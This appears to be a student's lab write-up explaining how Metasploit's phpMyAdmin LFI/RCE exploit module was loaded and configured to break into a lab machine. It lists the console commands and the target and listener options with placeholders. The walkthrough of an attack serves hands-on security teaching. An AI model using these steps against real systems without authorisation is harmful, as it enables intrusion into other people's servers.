In this lab we made use of the metasploit tool in order to break into two different machines and gain a foothold.  The first step was to enter the msf console mode, this is done through the command:   
msfconsole -q   
The next step is to identify the specific exploit which is going to be used. In the following command I will show the exploit I used in order to break into a box that was using phpmyadmin   
use exploit/multi/http/phpmyadmin_lfi_rce   
After this is done you must adjust the options for the exploit so that it can actually attack the target, you can check the options by using the options command which is:   
options   
Then you must set the option by using the set command, the following commands were used in this assignmnet:   
set USERNAME (username)   
set PASSWORD (password)   
set RHOSTS (ip of target)   
set LHOST (your ip)   
